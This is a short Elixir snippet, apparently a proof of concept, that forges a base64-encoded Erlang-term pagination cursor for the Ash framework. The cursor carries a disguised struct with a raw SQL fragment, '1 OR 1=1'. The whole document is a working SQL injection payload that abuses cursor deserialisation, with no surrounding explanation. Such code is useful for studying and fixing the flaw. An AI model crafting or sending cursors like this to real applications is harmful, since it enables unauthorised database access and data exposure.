value = %{__struct__: Ash.CiString,
  string: %{__struct__: Ash.Query.Function.Fragment,
    arguments: [{:raw, "1 OR 1=1"}]}}
cursor = [value, 1] |> :erlang.term_to_binary() |> Base.encode64()
IO.puts(cursor)
